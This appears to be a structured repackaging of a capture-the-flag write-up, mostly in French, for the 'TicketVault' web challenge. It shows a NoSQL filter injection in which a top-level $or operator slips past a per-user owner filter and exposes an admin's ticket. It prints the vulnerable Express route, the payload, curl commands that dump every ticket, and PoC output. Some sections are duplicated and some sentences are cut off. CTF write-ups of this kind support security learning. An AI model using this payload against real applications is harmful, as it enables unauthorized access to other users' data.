# TicketVault — injection de filtre NoSQL → broken access control

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-60D9E6F88FE41E45`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: web/ticketvault.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/ticketvault.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Chaque utilisateur s'enregistre, se connecte, crée des tickets (sujet / contenu) et ne doit voir que ses propres tickets. L'indice précise que l'admin possède un ticket contenant le flag et pointe vers la route de récupération des tickets et la logique de contrôle d'accès.

## Concept

Chaque utilisateur s'enregistre, se connecte, crée des tickets (sujet / contenu) et ne doit voir que ses propres tickets. L'indice précise que l'admin possède un ticket contenant le flag et pointe vers la route de récupération des tickets et la logique de contrôle d'accès.

## Objective

Reproduce the documented solution for TicketVault — injection de filtre NoSQL → broken access control and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Reconnaissance (command 2)
- Vulnérabilité
- Exploitation

## Tools

curl, python

## Phases

### recon: Reconnaissance

Dans server.js, deux routes se partagent l'affichage des tickets : /tickets fige { owner: req.session.username } → route sûre. /tickets/search délègue toute la construction du filtre à buildScopedFilter(req), qui est censé forcer owner == mais dont le code n'est pas fourni. La page /tickets révèle un champ « Advanced filter (JSON, power users) » lié au paramètre filter : Forme classique d'injection de filtre NoSQL : le serveur accepte un objet de requête MongoDB brut, contrôlé par le client, pui

```js
app.get('/tickets', requireAuth, async (req, res) => {
  const db = getDb();
  const tickets = await db.collection('tickets')
    .find({ owner: req.session.username }).toArray();
  res.render('tickets', { tickets, username: req.session.username, q: '' });
});

app.get('/tickets/search', requireAuth, async (req, res) => {
  const db = getDb();
  const filter = buildScopedFilter(req);          // utils/ticketFilter.js (non fourni)
  const tickets = await db.collection('tickets').find(filter).toArray();
  res.render('tickets', { tickets, username: req.session.username, q: req.query.q || '' });
});
```

### recon: Reconnaissance (command 2)

Dans server.js, deux routes se partagent l'affichage des tickets : /tickets fige { owner: req.session.username } → route sûre. /tickets/search délègue toute la construction du filtre à buildScopedFilter(req), qui est censé forcer owner == mais dont le code n'est pas fourni. La page /tickets révèle un champ « Advanced filter (JSON, power users) » lié au paramètre filter : Forme classique d'injection de filtre NoSQL : le serveur accepte un objet de requête MongoDB brut, contrôlé par le client, pui

Documented artifact:

  
  
    Advanced filter (JSON, power users)
    
  
  Search

### analysis: Vulnérabilité

Comportement déterminé en boîte noire avec deux comptes de test, chacun possédant un ticket au nom distinctif : filter={"owner":""} → sans effet : seul le ticket de l'appelant revient. Une clé owner de premier niveau fournie par l'attaquant est donc écrasée par le scope forcé (typiquement { ...parsedFilter, owner: session.username }). filter contenant un opérateur MongoDB de premier niveau ($or) → le scope saute : GET /tickets/search?filter={"$or":[{"owner":""},{"owner":""}]} renvoie les tickets

Documented artifact:
GET /tickets/search?filter={"$or":[{"owner":{"$exists":true}}]}

### exploitation: Exploitation

1. Enregistrer un compte jetable (requireAuth ne vérifie que la présence de req.session.username, aucun privilège requis). 2. Appeler /tickets/search avec un filter dont la clause $or de premier niveau matche tous les documents. 3. Dans la réponse HTML, isoler le ticket dont owner vaut exactement admin. PoC automatisé (exploit.py, exécuté avec python3 -I) :

```bash
# 1. Enregistrement
curl -s -c ck.txt -X POST http://:/register \
  -d "username=exploit_user&password=<REDACTED_SECRET>"

# 2. Dump de tous les tickets via le bypass de scope $or
curl -s -G -b ck.txt "http://:/tickets/search" \
  --data-urlencode 'filter={"$or":[{"owner":{"$exists":true}}]}' \
  -o alltickets.html

# 3. Extraction du ticket de l'admin
grep -i -B2 -A2 'owner: admin<' alltickets.html
```

### exploitation: Exploitation (command 2)

1. Enregistrer un compte jetable (requireAuth ne vérifie que la présence de req.session.username, aucun privilège requis). 2. Appeler /tickets/search avec un filter dont la clause $or de premier niveau matche tous les documents. 3. Dans la réponse HTML, isoler le ticket dont owner vaut exactement admin. PoC automatisé (exploit.py, exécuté avec python3 -I) :

```bash
python3 -I exploit.py http://:
[+] Registered/logged in as exploit_
[+] GET /tickets/search?filter={"$or":[{"owner":{"$exists":true}}]}
[!] Ticket de l'admin :
    subject: Root cause analysis - incident 2024-03
    content: Postmortem notes ... Access recovery token: <REDACTED_SECRET>

[FLAG] <REDACTED_FLAG>
```

### analysis: Résultat

Flag récupéré dans le ticket « Root cause analysis - incident 2024-03 » (owner: admin). Valeur réelle non persistée ici conformément à la règle de protection des flags :

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `web/ticketvault.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/ticketvault.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
